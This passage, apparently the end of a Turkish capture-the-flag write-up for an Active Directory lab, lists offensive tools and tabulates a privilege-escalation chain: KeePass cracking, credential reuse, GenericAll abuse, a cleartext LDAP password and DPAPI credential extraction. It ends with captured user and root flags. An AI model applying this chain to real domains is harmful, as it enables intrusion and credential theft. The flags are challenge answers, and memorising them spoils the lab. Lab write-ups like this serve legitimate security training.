`nmap`, `nxc (NetExec)`, `smbclient`, `net rpc`, `bloodhound-python` + BloodHound CE (`bloodhound-setup`/`bloodhound-start`), `keepass2john`, `john (John the Ripper)`, `keepassxc-cli`, `pywhisker`, `impacket-dacledit`, `bloodyAD`, `evil-winrm`, `unzip`, `impacket-dpapi`

### B. ACL / Yetki Zinciri Özeti

| Kaynak | Yetki/Yöntem | Hedef |
|---|---|---|
| levi.james | MemberOf | Developers (DEV paylaşımı) |
| DEV paylaşımı | recovery.kdbx (KeePass) | ant.edwards (credential reuse) |
| ant.edwards | MemberOf | SENIOR DEVS |
| SENIOR DEVS | GenericAll | adam.silver |
| adam.silver (Backups) | açık metin LDAP parolası | steph.cooper |
| steph.cooper | DPAPI Credential Manager | steph.cooper_adm |

### C. Flags

**User Flag:** `314048b7dc12cdcccb567b6436bf02da`
**Root Flag:** `225203310670156a26b77c0506e88f1a`
